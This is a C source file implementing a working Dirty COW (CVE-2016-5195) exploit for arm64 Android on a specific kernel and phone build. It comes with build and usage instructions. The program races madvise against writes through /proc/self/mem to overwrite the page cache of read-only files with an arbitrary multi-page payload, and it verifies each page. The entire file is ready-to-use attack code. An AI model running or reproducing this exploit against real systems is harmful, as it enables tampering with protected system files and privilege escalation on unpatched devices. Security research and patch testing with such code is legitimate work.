/*
 * dirtycow.c - CVE-2016-5195 (Dirty COW) page-cache overwrite for Android arm64 (kernel 3.10.90, Honor 8 B171).
 * Based on the public PoC structure by Phil Oester (kernel.org, Oct 2016); extended to multi-page payloads
 * with per-page verification.
 *
 * usage: dirtycow <target-file> <offset> <payload-file> [timeout_sec]
 *
 * Maps the pages of <target-file> that contain [offset, offset+len) with PROT_READ|MAP_PRIVATE,
 * then races madvise(MADV_DONTNEED) against a write through /proc/self/mem. When the race wins the
 * write lands in the page-cache page (read-only file, shared by every reader until reboot).
 * Nothing is ever written to disk; success is verified with pread() on the file itself.
 * Build: zig cc -target aarch64-linux-musl -O2 -static -no-pie -o dirtycow dirtycow.c
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <pthread.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/stat.h>

#define PAGE 4096
#define PAYLOAD_MAX (64 * 4096)

static void *map;
static size_t maplen;
static int fd;
static size_t off_in_map;
static unsigned char payload[PAYLOAD_MAX];
static size_t plen;
static volatile int stop;
static volatile unsigned long n_madv, n_write;
static int npages;

static void pin(int cpu)
{
	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	pthread_setaffinity_np(pthread_self(), sizeof(set), &set);
}

static void *madvise_proc(void *arg)
{
	pin(1);
	while (!stop) {
		madvise(map, maplen, MADV_DONTNEED);
		n_madv++;
	}
	return NULL;
}

static void *writer_proc(void *arg)
{
	int f = open("/proc/self/mem", O_RDWR);
	pin(2);
	if (f < 0) {
		fprintf(stderr, "[-] open /proc/self/mem: %s\n", strerror(errno));
		stop = 1;
		return NULL;
	}
	while (!stop) {
		lseek(f, (off_t)((char *)map + off_in_map), SEEK_SET);
		write(f, payload, plen);
		n_write++;
	}
	close(f);
	return NULL;
}

/* how many payload pages already match the page cache */
static int pages_done(void)
{
	int done = 0;
	size_t po = off_in_map & ~(size_t)(PAGE - 1);   /* payload begins at page base */
	size_t poff = off_in_map - po;
	unsigned char check[PAYLOAD_MAX];
	size_t i;
	for (i = 0; i < plen; i += PAGE) {
		size_t n = plen - i < PAGE ? plen - i : PAGE;
		if (pread(fd, check, n, (off_t)(po + poff + i)) == (ssize_t)n && memcmp(check, payload + i, n) == 0)
			done++;
	}
	(void)po; (void)poff;
	return done;
}

int main(int argc, char **argv)
{
	const char *target, *payfile;
	off_t offset;
	int timeout = 180;
	struct stat st;
	pthread_t t1, t2;
	unsigned char check[PAYLOAD_MAX];
	struct timespec ts;
	time_t t0, tlast;
	int pf;
	size_t page_base, end;

	if (argc < 4) {
		fprintf(stderr, "usage: %s <target-file> <offset> <payload-file> [timeout_sec]\n", argv[0]);
		return 2;
	}
	target = argv[1];
	offset = strtoul(argv[2], NULL, 0);
	payfile = argv[3];
	if (argc > 4) timeout = atoi(argv[4]);

	{ cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set); sched_setaffinity(0, sizeof(set), &set); }

	fd = open(target, O_RDONLY);
	if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", target, strerror(errno)); return 1; }
	if (fstat(fd, &st) < 0) { fprintf(stderr, "[-] fstat: %s\n", strerror(errno)); return 1; }
	if (offset >= st.st_size) { fprintf(stderr, "[-] offset %ld beyond file size %ld\n", (long)offset, (long)st.st_size); return 1; }

	pf = open(payfile, O_RDONLY);
	if (pf < 0) { fprintf(stderr, "[-] open payload: %s\n", strerror(errno)); return 1; }
	plen = read(pf, payload, PAYLOAD_MAX);
	close(pf);
	if (plen <= 0) { fprintf(stderr, "[-] payload empty\n"); return 1; }
	if (offset + (off_t)plen > st.st_size) {
		fprintf(stderr, "[-] payload (%ld bytes at %ld) exceeds file size %ld\n", (long)plen, (long)offset, (long)st.st_size);
		return 1;
	}

	if (pread(fd, check, plen, offset) == (ssize_t)plen && memcmp(check, payload, plen) == 0) {
		printf("[+] target already contains payload at offset %ld; nothing to do\n", (long)offset);
		return 0;
	}

	page_base = offset & ~(off_t)(PAGE - 1);
	off_in_map = offset - page_base;
	end = (offset + plen + PAGE - 1) & ~(off_t)(PAGE - 1);
	maplen = end - page_base;
	npages = (int)(maplen / PAGE);
	map = mmap(NULL, maplen, PROT_READ, MAP_PRIVATE, fd, page_base);
	if (map == MAP_FAILED) { fprintf(stderr, "[-] mmap: %s\n", strerror(errno)); return 1; }
	printf("[*] target %s (size %ld) offset %ld payload %ld bytes -> %d page(s)\n",
	       target, (long)st.st_size, (long)offset, (long)plen, npages);

	if (pthread_create(&t1, NULL, madvise_proc, NULL) || pthread_create(&t2, NULL, writer_proc, NULL)) {
		fprintf(stderr, "[-] pthread_create failed\n");
		return 1;
	}
	t0 = tlast = time(NULL);
	clock_gettime(CLOCK_MONOTONIC, &ts);
	srandom(ts.tv_nsec ^ ts.tv_sec);
	for (;;) {
		struct timespec req = { 0, 30000000 + (random() % 15000000) };
		int done;
		nanosleep(&req, NULL);
		done = pages_done();
		if (done == npages) {
			stop = 1;
			pthread_join(t1, NULL);
			pthread_join(t2, NULL);
			/* second opinion through a brand-new fd */
			pf = open(target, O_RDONLY);
			if (pf >= 0) {
				int r = pread(pf, check, plen, offset);
				close(pf);
				if (r != (int)plen || memcmp(check, payload, plen) != 0) {
					printf("[-] fresh-fd verify FAILED (r=%d); continuing\n", r);
					pthread_create(&t1, NULL, madvise_proc, NULL);
					pthread_create(&t2, NULL, writer_proc, NULL);
					stop = 0;
					continue;
				}
			}
			printf("[+] SUCCESS after %ld s: pages %d/%d, madvise=%lu writes=%lu\n",
			       (long)(time(NULL) - t0), done, npages, n_madv, n_write);
			return 0;
		}
		if (time(NULL) != tlast) {
			tlast = time(NULL);
			printf("[*] %ld s: pages %d/%d, madvise=%lu writes=%lu\n", (long)(tlast - t0), done, npages, n_madv, n_write);
			fflush(stdout);
		}
		if (tlast - t0 >= timeout) break;
	}
	stop = 1;
	pthread_join(t1, NULL);
	pthread_join(t2, NULL);
	printf("[-] TIMEOUT after %d s: pages %d/%d, madvise=%lu writes=%lu\n", timeout, pages_done(), npages, n_madv, n_write);
	return 1;
}
